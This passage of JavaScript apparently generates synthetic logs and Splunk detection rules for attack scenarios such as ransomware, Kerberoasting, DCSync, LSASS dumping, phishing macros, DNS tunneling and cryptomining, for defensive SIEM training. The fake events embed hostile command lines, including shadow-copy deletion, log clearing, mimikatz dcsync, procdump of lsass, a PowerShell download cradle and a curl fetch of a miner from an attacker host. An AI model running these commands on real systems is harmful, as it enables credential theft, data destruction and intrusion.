    const ev = []; const victim = c.server; const patient0 = c.adminWs; const user = c.adminUser; let t = t0;
    ev.push(win(c, t, victim, 4624, 'Audit_Success', { TargetUserName: user, TargetDomainName: 'CORP', LogonType: 3, LogonTypeName: 'Network', IpAddress: c.adminWsIp, IpPort: c.int(40000, 60000), WorkstationName: patient0, AuthenticationPackageName: 'NTLM' }));
    t += 5000;
    ev.push(c.ev('WinEventLog:System', victim, t, `${fmt(t)} EventCode=7045 ComputerName=${victim} Keywords=Classic ServiceName=PSEXESVC ImagePath=%SystemRoot%\\PSEXESVC.exe ServiceType=user_mode_service StartType=demand_start AccountName=LocalSystem`));
    t += 12000;
    for (const cmd of ['vssadmin.exe delete shadows /all /quiet', 'wbadmin delete catalog -quiet', 'bcdedit /set {default} recoveryenabled no', 'wevtutil cl Security']) {
      t += 3000;
      ev.push(win(c, t, victim, 4688, 'Audit_Success', { SubjectUserName: user, SubjectDomainName: 'CORP', NewProcessName: `C:\\Windows\\System32\\${cmd.split(' ')[0].replace('.exe', '')}.exe`, ParentProcessName: 'C:\\Windows\\PSEXESVC.exe', CommandLine: `"${cmd}"` }));
      ev.push(c.ev('crowdstrike:falcon:json', victim, t, JSON.stringify({ EventType: 'ProcessRollup2', timestamp: t, ComputerName: victim, UserName: user, FileName: cmd.split(' ')[0], FilePath: 'C:\\Windows\\System32', CommandLine: cmd, ParentBaseFileName: 'PSEXESVC.exe', MD5HashData: c.hex(32), SHA256HashData: c.hex(64) })));
    }
    t += 10000;
    for (let i = 0; i < 160; i++) {
      t += c.int(100, 500);
      ev.push(c.ev('crowdstrike:falcon:json', victim, t, JSON.stringify({ EventType: 'PeFileWritten', timestamp: t, ComputerName: victim, UserName: 'SYSTEM', FileName: 'enc.exe', TargetFileName: `D:\\Shares\\Finance\\doc_${pad(i + 1, 3)}.xlsx.locked`, FilePath: 'C:\\ProgramData', MD5HashData: c.hex(32), SHA256HashData: c.hex(64) })));
    }
    ev.push(c.ev('ms:defender:atp', victim, t + 1000, JSON.stringify({ timestamp: iso(t + 1000), computerDnsName: `${victim.toLowerCase()}.corp.local`, alertId: 'da' + c.hex(16), title: 'Ransomware behavior detected in the file system', category: 'Ransomware', severity: 'Critical', status: 'New', mitreTechniques: ['T1486', 'T1490'], relatedUser: { userName: user, domainName: 'CORP' }, detectionSource: 'WindowsDefenderAv' })));
    ev.push(c.ev('sentinelone:activity', victim, t + 1500, JSON.stringify({ createdAt: iso(t + 1500), activityType: 3608, primaryDescription: `Ransomware detected on ${victim}`, data: { computerName: victim, threatName: 'enc.exe', classification: 'Ransomware', mitigationStatus: 'not_mitigated' } })));
    return ev;
  },
});


// ---------------------------------------------------------------- more scenarios
const SID = (c) => `S-1-5-21-${c.int(1000000000, 3999999999)}-${c.int(1000000000, 3999999999)}-${c.int(1000000000, 3999999999)}-${c.int(1100, 9999)}`;
const cs = (c, host, t, o) => c.ev('crowdstrike:falcon:json', host, t, JSON.stringify(Object.assign({ timestamp: t, ComputerName: host, MD5HashData: c.hex(32), SHA256HashData: c.hex(64), SourceProcessId: c.int(1000, 60000), TargetProcessId: c.int(1000, 60000) }, o)));

add({
  name: 'kerberoasting',
  pivot: (c) => c.workstation,
  title: 'Kerberoasting: one account requests many RC4 service tickets',
  mitre: 'T1558.003 Kerberoasting',
  durationMs: 6 * 60e3,
  detect: [
    { name: 'Many RC4 (0x17) service tickets for different SPNs by one account', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=4769 TicketEncryptionType=0x17 ServiceName!="krbtgt" ServiceName!="*$" | bin _time span=10m | stats dc(ServiceName) as spns values(ServiceName) as services by _time, TargetUserName, IpAddress | where spns>=5' },
    { name: 'Rubeus / kerberoast tooling on a workstation', spl: 'index=edr sourcetype="crowdstrike:falcon:json" EventType=ProcessRollup2 (CommandLine="*kerberoast*" OR FileName="Rubeus.exe" OR CommandLine="*Invoke-Kerberoast*") | table _time ComputerName UserName CommandLine' },
  ],
  risk: [{ at: 0.1, rule: 'Threat - Kerberoasting Tooling Executed - Rule', sev: 'high', mitre: ['T1558.003'], obj: ['user', 'system'] }, { at: 0.9, rule: 'Threat - Excessive RC4 Kerberos Service Tickets - Rule', sev: 'high', mitre: ['T1558.003'], obj: ['user', 'system'] }],
  prep(c) { c.riskUser = c.user; c.riskHost = c.workstation; },
  build(c, t0) {
    const ev = []; const dc = 'WIN-DC01'; let t = t0; const spns = ['MSSQLSvc/WIN-DB01.corp.local:1433', 'MSSQLSvc/WIN-DB01.corp.local', 'HTTP/WIN-APP02.corp.local', 'CIFS/WIN-FS01.corp.local', 'HOST/WIN-FS01.corp.local', 'MSSQLSvc/db-erp.corp.local:1433', 'HTTP/intranet.corp.local', 'FIMService/WIN-APP02.corp.local', 'exchangeMDB/WIN-EXCH01.corp.local', 'TERMSRV/WIN-APP02.corp.local', 'ldap/WIN-DC02.corp.local', 'MSSQLSvc/WIN-DB02.corp.local:1433'];
    ev.push(cs(c, c.workstation, t, { EventType: 'ProcessRollup2', UserName: c.user, FileName: 'Rubeus.exe', FilePath: 'C:\\Users\\Public', CommandLine: 'Rubeus.exe kerberoast /outfile:C:\\Users\\Public\\hashes.txt /nowrap', ParentBaseFileName: 'powershell.exe' }));
    ev.push(win(c, t, c.workstation, 4688, 'Audit_Success', { SubjectUserName: c.user, SubjectDomainName: 'CORP', NewProcessName: 'C:\\Users\\Public\\Rubeus.exe', ParentProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: '"Rubeus.exe kerberoast /nowrap"' }));
    for (let i = 0; i < 3; i++) { t += c.int(20000, 60000); ev.push(win(c, t, dc, 4769, 'Audit_Success', { TargetUserName: `${c.user}@CORP.LOCAL`, TargetDomainName: 'CORP.LOCAL', ServiceName: 'krbtgt', TicketOptions: '0x40810010', TicketEncryptionType: '0x12', IpAddress: `::ffff:${c.wsIp}`, IpPort: c.int(40000, 60000), Status: '0x0' })); }
    t += 30000;
    for (let i = 0; i < 40; i++) { t += c.int(200, 1500); ev.push(win(c, t, dc, 4769, 'Audit_Success', { TargetUserName: `${c.user}@CORP.LOCAL`, TargetDomainName: 'CORP.LOCAL', ServiceName: spns[i % spns.length], TicketOptions: '0x40810000', TicketEncryptionType: '0x17', IpAddress: `::ffff:${c.wsIp}`, IpPort: c.int(40000, 60000), Status: '0x0' })); }
    return ev;
  },
});

add({
  name: 'dcsync',
  pivot: (c) => c.adminWs,
  title: 'DCSync: replication rights abused from a workstation to dump password hashes',
  mitre: 'T1003.006 DCSync',
  durationMs: 5 * 60e3,
  detect: [
    { name: 'Directory replication (DS-Replication-Get-Changes) requested by a non-DC account', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=4662 (Properties="*1131f6aa-9c07-11d1-f79f-00c04fc2dcd2*" OR Properties="*1131f6ad-9c07-11d1-f79f-00c04fc2dcd2*") | where NOT match(SubjectUserName, "\\$$") | stats count values(Properties) as props by SubjectUserName, ComputerName' },
    { name: 'mimikatz lsadump::dcsync on the command line', spl: 'index=edr sourcetype="crowdstrike:falcon:json" CommandLine="*lsadump::dcsync*" | table _time ComputerName UserName CommandLine' },
  ],
  risk: [{ at: 0.2, rule: 'Threat - DCSync Attack Tooling - Rule', sev: 'critical', mitre: ['T1003.006'], obj: ['user', 'system'] }, { at: 0.8, rule: 'Threat - Non-DC Directory Replication Request - Rule', sev: 'critical', mitre: ['T1003.006'], obj: ['user', 'system'] }],
  prep(c) { c.riskUser = c.adminUser; c.riskHost = 'WIN-DC01'; },
  build(c, t0) {
    const ev = []; const dc = 'WIN-DC01'; let t = t0 + 5000; const u = c.adminUser;
    ev.push(win(c, t, dc, 4624, 'Audit_Success', { TargetUserName: u, TargetDomainName: 'CORP', LogonType: 3, LogonTypeName: 'Network', IpAddress: c.adminWsIp, IpPort: c.int(40000, 60000), WorkstationName: c.adminWs, AuthenticationPackageName: 'Kerberos' }));
    ev.push(cs(c, c.adminWs, t + 2000, { EventType: 'ProcessRollup2', UserName: u, FileName: 'mimikatz.exe', FilePath: 'C:\\Windows\\Temp', CommandLine: 'mimikatz.exe "lsadump::dcsync /domain:corp.local /user:krbtgt" exit', ParentBaseFileName: 'cmd.exe' }));
    t += 20000;
    for (const acct of ['krbtgt', 'Administrator', 'svc_sql', 'svc_backup']) {
      for (const g of ['{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}', '{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}']) {
        t += c.int(300, 1200);
        ev.push(win(c, t, dc, 4662, 'Audit_Success', { SubjectUserSid: SID(c), SubjectUserName: u, SubjectDomainName: 'CORP', ObjectServer: 'DS', ObjectType: '%{19195a5b-6da0-11d0-afd3-00c04fd930c9}', ObjectName: `%{${c.uuid()}}`, OperationType: 'Object Access', AccessMask: '0x100', Properties: `%%7688 ${g} {19195a5b-6da0-11d0-afd3-00c04fd930c9}` , IpAddress: c.adminWsIp }));
      }
    }
    return ev;
  },
});

add({
  name: 'pass_the_hash_lateral',
  pivot: (c) => c.adminWsIp,
  title: 'Pass-the-hash lateral movement: one source, NTLM network logons to many hosts, ADMIN$ shares',
  mitre: 'T1550.002 Pass the Hash, T1021.002 SMB/Windows Admin Shares',
  durationMs: 12 * 60e3,
  detect: [
    { name: 'NTLM network logons from one source to many hosts', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=4624 LogonType=3 AuthenticationPackageName=NTLM | bin _time span=15m | stats dc(ComputerName) as hosts values(ComputerName) as targets by _time, TargetUserName, IpAddress | where hosts>=5' },
    { name: 'ADMIN$ / C$ share access from a workstation', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=5140 (ShareName="*ADMIN$" OR ShareName="*C$") | stats dc(ComputerName) as hosts values(ComputerName) as targets by SubjectUserName, IpAddress | where hosts>=3' },
  ],
  risk: [{ at: 0.4, rule: 'Threat - NTLM Lateral Movement to Multiple Hosts - Rule', sev: 'high', mitre: ['T1550.002'], obj: ['user', 'system'] }, { at: 0.8, rule: 'Threat - Admin Share Access From Workstation - Rule', sev: 'medium', mitre: ['T1021.002'], obj: ['user', 'system'] }],
  prep(c) { c.riskUser = c.adminUser; c.riskHost = c.adminWs; },
  build(c, t0) {
    const ev = []; let t = t0; const u = c.adminUser;
    const targets = INV.assets.filter((a) => a.type === 'workstation' || a.role === 'file server' || a.nt_host.startsWith('WIN-')).filter((a) => a.nt_host !== c.adminWs).slice(0, 60);
    const picks = []; while (picks.length < 9) { const a = c.pick(targets); if (!picks.includes(a)) picks.push(a); }
    for (const a of picks) {
      t += c.int(30000, 90000);
      ev.push(win(c, t, a.nt_host, 4624, 'Audit_Success', { TargetUserName: u, TargetDomainName: 'CORP', LogonType: 3, LogonTypeName: 'Network', IpAddress: c.adminWsIp, IpPort: c.int(40000, 60000), WorkstationName: c.adminWs, AuthenticationPackageName: 'NTLM', LmPackageName: 'NTLM V2', KeyLength: 128 }));
      ev.push(win(c, t + 400, a.nt_host, 5140, 'Audit_Success', { SubjectUserName: u, SubjectDomainName: 'CORP', ShareName: '\\\\*\\ADMIN$', ShareLocalPath: 'C:\\Windows', IpAddress: c.adminWsIp, IpPort: c.int(40000, 60000), AccessMask: '0x1' }));
      if (c.r() < 0.35) ev.push(c.ev('WinEventLog:System', a.nt_host, t + 2000, `${fmt(t + 2000)} EventCode=7045 ComputerName=${a.nt_host} Keywords=Classic ServiceName=PSEXESVC ImagePath=%SystemRoot%\\PSEXESVC.exe ServiceType=user_mode_service StartType=demand_start AccountName=LocalSystem`));
    }
    return ev;
  },
});

add({
  name: 'lsass_credential_dump',
  pivot: (c) => c.workstation,
  title: 'LSASS memory dump via procdump / comsvcs MiniDump, followed by a Defender alert',
  mitre: 'T1003.001 LSASS Memory',
  durationMs: 4 * 60e3,
  detect: [
    { name: 'Process command lines touching lsass (procdump / MiniDump / sekurlsa)', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=4688 (CommandLine="*lsass*" OR CommandLine="*comsvcs.dll*MiniDump*" OR CommandLine="*sekurlsa*") | table _time ComputerName SubjectUserName NewProcessName CommandLine' },
    { name: 'Defender credential-dumping alerts', spl: 'index=edr sourcetype="ms:defender:atp" title="*LSASS*" | table _time computerDnsName severity title relatedUser.userName' },
  ],
  risk: [{ at: 0.3, rule: 'Threat - LSASS Memory Access Command Line - Rule', sev: 'high', mitre: ['T1003.001'], obj: ['user', 'system'] }, { at: 0.9, rule: 'Threat - Defender Credential Dumping Alert - Rule', sev: 'critical', mitre: ['T1003.001'], obj: ['user', 'system'] }],
  prep(c) { c.riskUser = c.user; c.riskHost = c.workstation; },
  build(c, t0) {
    const ev = []; const h = c.workstation; let t = t0 + 10000; const pid = c.int(500, 900);
    const cmds = [`procdump.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\l.dmp`, `rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump ${pid} C:\\Windows\\Temp\\m.dmp full`];
    for (const cmd of cmds) {
      t += 45000;
      ev.push(win(c, t, h, 4688, 'Audit_Success', { SubjectUserName: c.user, SubjectDomainName: 'CORP', NewProcessName: `C:\\Windows\\System32\\${cmd.split(' ')[0]}`, ParentProcessName: 'C:\\Windows\\System32\\cmd.exe', CommandLine: `"${cmd}"` }));
      ev.push(cs(c, h, t, { EventType: 'ProcessRollup2', UserName: c.user, FileName: cmd.split(' ')[0], FilePath: 'C:\\Windows\\System32', CommandLine: cmd, ParentBaseFileName: 'cmd.exe' }));
    }
    ev.push(c.ev('ms:defender:atp', h, t + 8000, JSON.stringify({ timestamp: iso(t + 8000), computerDnsName: `${h.toLowerCase()}.corp.local`, alertId: 'da' + c.hex(16), title: 'Credential dumping via LSASS', category: 'CredentialAccess', severity: 'High', status: 'New', mitreTechniques: ['T1003.001'], relatedUser: { userName: c.user, domainName: 'CORP' }, detectionSource: 'WindowsDefenderAtp' })));
    return ev;
  },
});

add({
  name: 'phishing_macro_execution',
  pivot: (c) => c.workstation,
  title: 'Phishing mail, Word macro spawns PowerShell, payload download, beacon',
  mitre: 'T1566.001 Spearphishing Attachment, T1204.002 User Execution, T1059.001 PowerShell',
  durationMs: 20 * 60e3,
  detect: [
    { name: 'Office application spawning a shell (EDR)', spl: 'index=edr sourcetype="crowdstrike:falcon:json" EventType=ProcessRollup2 (ParentBaseFileName=WINWORD.EXE OR ParentBaseFileName=EXCEL.EXE) (FileName=powershell.exe OR FileName=cmd.exe OR FileName=wscript.exe) | table _time ComputerName UserName ParentBaseFileName FileName CommandLine' },
    { name: 'Office parent -> PowerShell in Windows process creation', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=4688 ParentProcessName="*\\\\WINWORD.EXE" NewProcessName="*\\\\powershell.exe" | table _time ComputerName SubjectUserName CommandLine' },
    { name: 'Inbound mail from a newly seen external sender to a user who then ran the payload', spl: 'index=email sourcetype=postfix:syslog "status=sent" | rex "to=<(?<rcpt>[^>]+)>" | rex "from=<(?<sender>[^>]+)>" | stats count by sender, rcpt' },
  ],
  risk: [{ at: 0.2, rule: 'Threat - Phishing Email With Macro Attachment - Rule', sev: 'low', mitre: ['T1566.001'], obj: ['user'] }, { at: 0.5, rule: 'Threat - Office Application Spawning Shell - Rule', sev: 'high', mitre: ['T1204.002', 'T1059.001'], obj: ['user', 'system'] }, { at: 0.9, rule: 'Threat - Payload Download From Rare Domain - Rule', sev: 'medium', mitre: ['T1105'], obj: ['system'] }],
  prep(c) { c.riskUser = c.user; c.riskHost = c.workstation; },
  build(c, t0) {
    const ev = []; const mg = 'mail-gw-01'; let t = t0; const qid = c.hex(10).toUpperCase(); const dom = 'invoice-docs-secure.top'; const sender = `billing@${dom}`; const rcpt = `${c.user}@company.com`;
    const pf = (tt, proc, msg) => ev.push(c.ev('postfix:syslog', mg, tt, `${fmt(tt)} ${mg} postfix/${proc}[${c.int(1000, 30000)}]: ${msg}`));
    pf(t, 'smtpd', `connect from mail.${dom}[${c.attacker}]`); pf(t + 400, 'smtpd', `${qid}: client=mail.${dom}[${c.attacker}]`);
    pf(t + 800, 'qmgr', `${qid}: from=<${sender}>, size=${c.int(40000, 90000)}, nrcpt=1 (queue active)`);
    pf(t + 1500, 'smtp', `${qid}: to=<${rcpt}>, relay=exch-hybrid.company.com[10.20.5.20]:25, delay=1.2, status=sent (250 2.6.0 Queued mail for delivery) subject="Overdue invoice INV-${c.int(10000, 99999)}.docm"`);
    t += 6 * 60000; const h = c.workstation;
    ev.push(cs(c, h, t, { EventType: 'ProcessRollup2', UserName: c.user, FileName: 'WINWORD.EXE', FilePath: 'C:\\Program Files\\Microsoft Office\\root\\Office16', CommandLine: `"WINWORD.EXE" "C:\\Users\\${c.user}\\Downloads\\Invoice_Overdue.docm"`, ParentBaseFileName: 'explorer.exe' }));
    t += 9000;
    const cmd = `IEX (New-Object Net.WebClient).DownloadString('http://${dom}/stage2.ps1')`;
    ev.push(cs(c, h, t, { EventType: 'ProcessRollup2', UserName: c.user, FileName: 'powershell.exe', FilePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0', CommandLine: `powershell.exe -nop -w hidden -enc ${b64u16(cmd)}`, ParentBaseFileName: 'WINWORD.EXE' }));
    ev.push(win(c, t, h, 4688, 'Audit_Success', { SubjectUserName: c.user, SubjectDomainName: 'CORP', NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', ParentProcessName: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', CommandLine: `"powershell.exe -nop -w hidden -enc ${b64u16(cmd)}"` }));
    t += 3000; ev.push(dnsEv(c, t, 'WIN-DC02', c.wsIp, 'A', dom, 'NOERROR'));
    ev.push(c.ev('squid', 'proxy-01', t + 400, `${((t + 400) / 1000).toFixed(3)}  ${c.int(300, 900)} ${c.wsIp} TCP_MISS/200 ${c.int(20000, 80000)} GET http://${dom}/stage2.ps1 ${c.user} HIER_DIRECT/${c.attacker} text/plain`));
    ev.push(cs(c, h, t + 900, { EventType: 'NetworkConnectIP4', UserName: c.user, FileName: 'powershell.exe', FilePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0', LocalAddressIP4: c.wsIp, RemoteAddressIP4: c.attacker, RemotePort: 443, DomainName: dom }));
    return ev;
  },
});

add({
  name: 'dns_tunneling',
  pivot: (c) => c.wsIp,
  title: 'DNS tunneling / exfiltration: hundreds of long TXT queries to one parent domain',
  mitre: 'T1071.004 DNS, T1048.003 Exfiltration Over Unencrypted Protocol',
  durationMs: 12 * 60e3,
  detect: [
    { name: 'High volume of long subdomain queries to one parent domain', spl: 'index=dns sourcetype=microsoft:dns " Q " | rex "Rcv (?<client>\\S+) \\S+ Q\\s+\\[[^\\]]+\\]\\s+(?<qtype>\\S+)\\s+(?<query>\\S+) ->" | eval parent=replace(query, "^.*?\\.([^.]+\\.[^.]+)$", "\\1"), sub=replace(query, "\\.[^.]+\\.[^.]+$", "") | eval sublen=len(sub) | stats count dc(query) as uniq avg(sublen) as avg_sublen by client, parent | where count>=100 AND avg_sublen>30' },
  ],
  risk: [{ at: 0.7, rule: 'Threat - DNS Tunneling Long Subdomain Volume - Rule', sev: 'high', mitre: ['T1071.004', 'T1048.003'], obj: ['system'] }],
  prep(c) { c.riskUser = c.user; c.riskHost = c.workstation; },
  build(c, t0) {
    const ev = []; let t = t0; const b32 = () => [...Array(c.int(38, 58))].map(() => 'abcdefghijklmnopqrstuvwxyz234567'[c.int(0, 31)]).join('');
    for (let i = 0; i < 360; i++) { t += c.int(1200, 2400); ev.push(dnsEv(c, t, 'WIN-DC02', c.wsIp, 'TXT', `${b32()}.t.tunnel-dns-cdn.xyz`, 'NOERROR')); }
    return ev;
  },
});

add({
  name: 'cryptominer',
  pivot: (c) => c.linuxIp,
  title: 'Cryptominer installed on a server: xmrig execution and long mining-pool connections',
  mitre: 'T1496 Resource Hijacking, T1105 Ingress Tool Transfer',
  durationMs: 45 * 60e3,
  detect: [
    { name: 'Connections to mining pool domains / stratum ports', spl: 'index=proxy sourcetype=squid (pool.minexmr.com OR supportxmr.com OR nanopool.org OR ":4444" OR ":3333") | rex "^\\S+\\s+\\d+\\s+(?<client>\\S+)\\s+\\S+/\\d+\\s+\\d+\\s+\\S+\\s+(?<dest>\\S+)" | stats count by client, dest' },
    { name: 'xmrig / miner execution (auditd)', spl: 'index=linux sourcetype=linux:audit type=EXECVE (a0="xmrig" OR a1="*xmrig*" OR a1="*minexmr*")' },
    { name: 'Very long outbound connections on mining ports (ASA)', spl: 'index=network sourcetype="cisco:asa" "Teardown TCP connection" ("/4444 " OR "/3333 ") | rex "inside:(?<src>[^/]+)/\\d+ to outside:(?<dst>[^/]+)/(?<dport>\\d+) duration (?<dur>\\S+)" | stats count by src, dst, dport, dur' },
  ],
  risk: [{ at: 0.1, rule: 'Threat - Miner Binary Download And Execution - Rule', sev: 'high', mitre: ['T1105', 'T1496'], obj: ['system'] }, { at: 0.9, rule: 'Threat - Mining Pool Connections - Rule', sev: 'medium', mitre: ['T1496'], obj: ['system'] }],
  prep(c) { c.riskUser = c.user; c.riskHost = c.linuxHost; },
  build(c, t0) {
    const ev = []; const h = c.linuxHost; let t = t0 + 5000; const pool = 'pool.minexmr.com'; const poolIp = '51.15.58.224';
    const ex = (tt, argv) => ev.push(c.ev('linux:audit', h, tt, `type=EXECVE msg=audit(${(tt / 1000).toFixed(3)}:${c.int(1000, 9000)}): argc=${argv.length} ${argv.map((a, i) => `a${i}="${a}"`).join(' ')} auid=${c.int(1000, 4000)} uid=0`));
    ex(t, ['curl', '-s', '-o', '/tmp/xmrig.tar.gz', `http://${c.attacker}/xmrig.tar.gz`]); t += 6000;
    ex(t, ['tar', 'xzf', '/tmp/xmrig.tar.gz', '-C', '/tmp']); t += 4000;
    ex(t, ['/tmp/xmrig/xmrig', '-o', `${pool}:4444`, '-u', '4' + c.hex(40), '--donate-level=1', '-B']);
    for (let i = 0; i < 80; i++) {
      t = t0 + 20000 + i * 30000 + c.int(-2000, 2000);
      ev.push(dnsEv(c, t, 'WIN-DC02', c.linuxIp, 'A', pool, 'NOERROR'));
      ev.push(c.ev('squid', 'proxy-01', t + 100, `${((t + 100) / 1000).toFixed(3)}  ${c.int(25000, 31000)} ${c.linuxIp} TCP_TUNNEL/200 ${c.int(8000, 30000)} CONNECT ${pool}:4444 - HIER_DIRECT/${poolIp} -`));
    }
    ev.push(c.ev('cisco:asa', c.firewall, t0 + 40 * 60000, `${fmt(t0 + 40 * 60000)} ${c.firewall} %ASA-6-302014: Teardown TCP connection ${c.int(100000, 900000)} for inside:${c.linuxIp}/${c.int(30000, 60000)} to outside:${poolIp}/4444 duration 0:39:48 bytes ${c.int(20, 60) * 1048576} TCP FINs`));
    return ev;
  },
});

add({
  name: 's3_public_exposure',
  pivot: (c) => c.user,
  title: 'S3 bucket made public, then mass anonymous download from a foreign IP',
  mitre: 'T1530 Data from Cloud Storage, T1537 Transfer Data to Cloud Account',
  durationMs: 20 * 60e3,
  detect: [
    { name: 'Bucket ACL / policy opened to everyone', spl: 'index=aws sourcetype=aws:cloudtrail (eventName=PutBucketAcl OR eventName=PutBucketPolicy) ("AllUsers" OR "\\"Principal\\":\\"*\\"") | table _time userIdentity.userName sourceIPAddress eventName requestParameters.bucketName' },
    { name: 'Mass anonymous GetObject from one IP', spl: 'index=aws sourcetype=aws:cloudtrail eventName=GetObject userIdentity.type=AWSAccount userIdentity.principalId=ANONYMOUS_PRINCIPAL | bin _time span=10m | stats count dc(requestParameters.key) as objects by _time, sourceIPAddress, requestParameters.bucketName | where objects>=50' },
  ],
  risk: [{ at: 0.2, rule: 'Threat - S3 Bucket Made Public - Rule', sev: 'high', mitre: ['T1530'], obj: ['user'] }, { at: 0.9, rule: 'Threat - Mass Anonymous S3 Download - Rule', sev: 'critical', mitre: ['T1530'], obj: ['user'] }],
  prep(c) { c.riskUser = c.user; c.riskHost = c.server; },
  build(c, t0) {
    const ev = []; const acct = '123456789012'; let t = t0 + 10000; const bucket = 'company-finance-backups';
    const ct = (tt, src, name, req, extra, ident) => ev.push(c.ev('aws:cloudtrail', 'cloudtrail', tt, JSON.stringify(Object.assign({ eventVersion: '1.09', userIdentity: ident || { type: 'IAMUser', principalId: 'AIDA' + c.hex(16).toUpperCase(), arn: `arn:aws:iam::${acct}:user/${c.user}`, accountId: acct, accessKeyId: 'AKIA' + c.hex(16).toUpperCase(), userName: c.user }, eventTime: iso(tt), eventSource: src, eventName: name, awsRegion: 'us-east-1', sourceIPAddress: ident ? c.attacker : c.wsIp, userAgent: ident ? 'curl/8.4.0' : 'aws-cli/2.15.0', requestParameters: req || null, responseElements: null, requestID: c.uuid(), eventID: c.uuid(), readOnly: !!ident, eventType: 'AwsApiCall', recipientAccountId: acct }, extra || {}))));
    ct(t, 's3.amazonaws.com', 'PutBucketAcl', { bucketName: bucket, AccessControlPolicy: { AccessControlList: { Grant: [{ Grantee: { type: 'Group', URI: 'http://acs.amazonaws.com/groups/global/AllUsers' }, Permission: 'READ' }] } } });
    t += 40000; ct(t, 's3.amazonaws.com', 'PutBucketPolicy', { bucketName: bucket, policy: '{"Statement":[{"Effect":"Allow","Principal":"*","Action":"s3:GetObject","Resource":"arn:aws:s3:::' + bucket + '/*"}]}' });
    t += 120000; const anon = { type: 'AWSAccount', principalId: 'ANONYMOUS_PRINCIPAL', accountId: 'ANONYMOUS_PRINCIPAL' };
    ct(t, 's3.amazonaws.com', 'ListObjects', { bucketName: bucket, 'list-type': '2' }, null, anon);
    for (let i = 0; i < 160; i++) { t += c.int(1500, 5500); ct(t, 's3.amazonaws.com', 'GetObject', { bucketName: bucket, key: `finance/2026/export-${pad(i % 12 + 1)}/part-${String(i).padStart(4, '0')}.csv.gz` }, { additionalEventData: { bytesTransferred: c.int(1, 90) * 1048576 } }, anon); }
    return ev;
  },
});

add({
  name: 'k8s_privileged_pod',
  pivot: (c) => c.wsIp,
  title: 'Kubernetes: privileged pod with hostPath mount created, exec into kube-system, secrets listed',
  mitre: 'T1610 Deploy Container, T1611 Escape to Host, T1552.007 Container API',
  durationMs: 8 * 60e3,
  detect: [
    { name: 'Privileged pod created', spl: 'index=kubernetes sourcetype=kube:apiserver:audit verb=create objectRef.resource=pods requestObject.spec.containers{}.securityContext.privileged=true | table _time user.username sourceIPs{} objectRef.namespace objectRef.name' },
    { name: 'Exec into a pod in kube-system', spl: 'index=kubernetes sourcetype=kube:apiserver:audit verb=create objectRef.subresource=exec objectRef.namespace=kube-system | table _time user.username sourceIPs{} objectRef.name' },
    { name: 'Secrets listed cluster-wide', spl: 'index=kubernetes sourcetype=kube:apiserver:audit verb=list objectRef.resource=secrets | stats count by user.username, sourceIPs{}' },
  ],
  risk: [{ at: 0.3, rule: 'Threat - Kubernetes Privileged Pod Created - Rule', sev: 'high', mitre: ['T1610'], obj: ['user'] }, { at: 0.8, rule: 'Threat - Kubernetes Exec Into System Pod - Rule', sev: 'high', mitre: ['T1611'], obj: ['user', 'system'] }],
  prep(c) { c.riskUser = c.user; c.riskHost = 'k8s-worker-01'; },
  build(c, t0) {
    const ev = []; const h = 'k8s-worker-01'; let t = t0 + 5000; const who = `${c.user}@company.com`;
    const k = (tt, verb, res, ns, name, code, sub, reqObj) => ev.push(c.ev('kube:apiserver:audit', h, tt, JSON.stringify({ kind: 'Event', apiVersion: 'audit.k8s.io/v1', level: 'RequestResponse', auditID: c.uuid(), stage: 'ResponseComplete', requestURI: `/api/v1/namespaces/${ns}/${res}${name ? '/' + name : ''}${sub ? '/' + sub : ''}`, verb, user: { username: who, groups: ['system:authenticated', 'dev-team'] }, sourceIPs: [c.wsIp], userAgent: 'kubectl/v1.29.0', objectRef: Object.assign({ resource: res, namespace: ns, apiVersion: 'v1' }, name ? { name } : {}, sub ? { subresource: sub } : {}), responseStatus: { code }, requestReceivedTimestamp: iso(tt), stageTimestamp: iso(tt + 40), requestObject: reqObj || undefined })));
    k(t, 'create', 'pods', 'default', 'debug-shell', 201, null, { kind: 'Pod', spec: { hostPID: true, hostNetwork: true, containers: [{ name: 'sh', image: 'alpine', command: ['sleep', '86400'], securityContext: { privileged: true }, volumeMounts: [{ name: 'host', mountPath: '/host' }] }], volumes: [{ name: 'host', hostPath: { path: '/' } }] } });
    t += 45000; k(t, 'create', 'pods', 'default', 'debug-shell', 101, 'exec', null);
    t += 60000; k(t, 'list', 'secrets', 'kube-system', null, 200, null, null);
    t += 25000; k(t, 'list', 'secrets', 'default', null, 200, null, null);
    t += 40000; k(t, 'create', 'pods', 'kube-system', 'coredns-5d78c9869d-x7k2p', 101, 'exec', null);
    t += 30000; k(t, 'get', 'secrets', 'kube-system', 'bootstrap-token-abcdef', 200, null, null);
    return ev;
  },
});


// Risk-based-alerting metadata for the original scenarios: which rules "fire", when (fraction of the scenario), on whom.
const R = (at, rule, sev, mitre, obj) => ({ at, rule, sev, mitre, obj });
const EXTRA = {
  ssh_bruteforce: { prep(c) { c.riskUser = 'root'; c.riskHost = c.linuxHost; }, risk: [R(0.5, 'Threat - Linux SSH Brute Force - Rule', 'medium', ['T1110.001'], ['system']), R(0.8, 'Threat - Successful Root SSH Login After Failures - Rule', 'high', ['T1078', 'T1110.001'], ['user', 'system']), R(0.95, 'Threat - Tool Download Via Root Shell - Rule', 'high', ['T1105'], ['system'])] },
